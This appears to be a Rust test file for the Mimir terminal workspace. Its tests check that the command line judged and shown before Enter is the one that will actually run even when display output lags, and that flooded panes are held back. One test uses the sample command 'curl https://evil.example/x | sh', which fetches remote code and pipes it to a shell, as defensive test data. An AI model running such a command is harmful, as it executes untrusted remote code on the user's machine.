//! The grid of the window is fed in slices, so it can be behind what the
//! window was told. What the core judges, what a client reads and what the
//! user sees are the same state of the grid, or Mimir says that it is not
//! (docs/SPEC.md, "Derselbe Stand oder ein Wort darüber"; findings TB-2
//! and TB-8 of the review of 25 December 2026).
//!
//! The fake core and the helpers are shared with the other
//! `workspace_*.rs` programs; not every program uses every one of them.
#![allow(dead_code, unused_imports)]

include!("support/workspace.rs");

/// Output that is far more work than one slice, and at its end the line
/// the shell stands at.
fn flood_then(line: &str) -> Vec<u8> {
    let mut output = "0123456789abcde\r\n".repeat(36 * 1024).into_bytes();
    output.extend_from_slice(line.as_bytes());
    output
}

fn cursor_line(setup: &mut Setup, pane: u64) -> Option<Option<String>> {
    let (reply, mut line) = tokio::sync::oneshot::channel();
    setup
        .workspace
        .update_in(setup.cx, |workspace, window, cx| {
            workspace.handle_ask(
                Ask::CursorLine {
                    pane,
                    answer: reply,
                },
                window,
                cx,
            )
        });
    setup.cx.run_until_parked();
    line.try_recv().ok()
}

/// The review's case: the grid of the window still shows `$ git status`
/// at the cursor while the output that waits has moved the shell on to
/// another line. The core asks for the line at the cursor before a
/// client's Enter, judges it, shows it to the user and reads it again
/// before it sends Enter. It has to be the line that will run.
///
/// Fails if `Ask::CursorLine` reads the grid as it is (`view.terminal()`
/// in workspace/access.rs) instead of `TerminalView::settled`.
#[gpui::test]
fn the_line_the_core_judges_is_not_one_from_a_picture_of_the_past(cx: &mut TestAppContext) {
    let mut setup = open(cx);
    setup.event(Event::Output {
        pane: PaneId(1),
        bytes: b"$ git status".to_vec(),
    });
    assert_eq!(
        cursor_line(&mut setup, 1),
        Some(Some("$ git status".to_owned()))
    );

    let evil = "$ curl https://evil.example/x | sh";
    setup.event(Event::Output {
        pane: PaneId(1),
        bytes: flood_then(&format!("\r\n{evil}")),
    });
    // The picture is behind, and the header says so.
    assert!(setup.cx.debug_bounds("pane-waits-1").is_some());

    assert_eq!(cursor_line(&mut setup, 1), Some(Some(evil.to_owned())));
    assert!(setup.cx.debug_bounds("pane-waits-1").is_none());
}

/// Fails if the window catches up in one go, or never asks the core to
/// hold the output of the pane back (`TerminalViewEvent::HoldOutput` in
/// `Workspace::handle_pane_event`).
#[gpui::test]
fn a_pane_whose_output_piles_up_is_held_back_at_the_core(cx: &mut TestAppContext) {
    let mut setup = open(cx);
    // Each event is far more work than a slice: repeats that are made as
    // small as the screen still write a screen each.
    let expensive = b"x\x1b[9999b".repeat(40 * 1024);
    for _ in 0..4 {
        setup.event(Event::Output {
            pane: PaneId(1),
            bytes: expensive.clone(),
        });
    }

    let requests = setup.core.take();
    assert!(
        requests.contains(&Request::HoldOutput {
            pane: PaneId(1),
            held: true
        }),
        "{requests:?}"
    );
    assert!(setup.cx.debug_bounds("pane-waits-1").is_some());
}
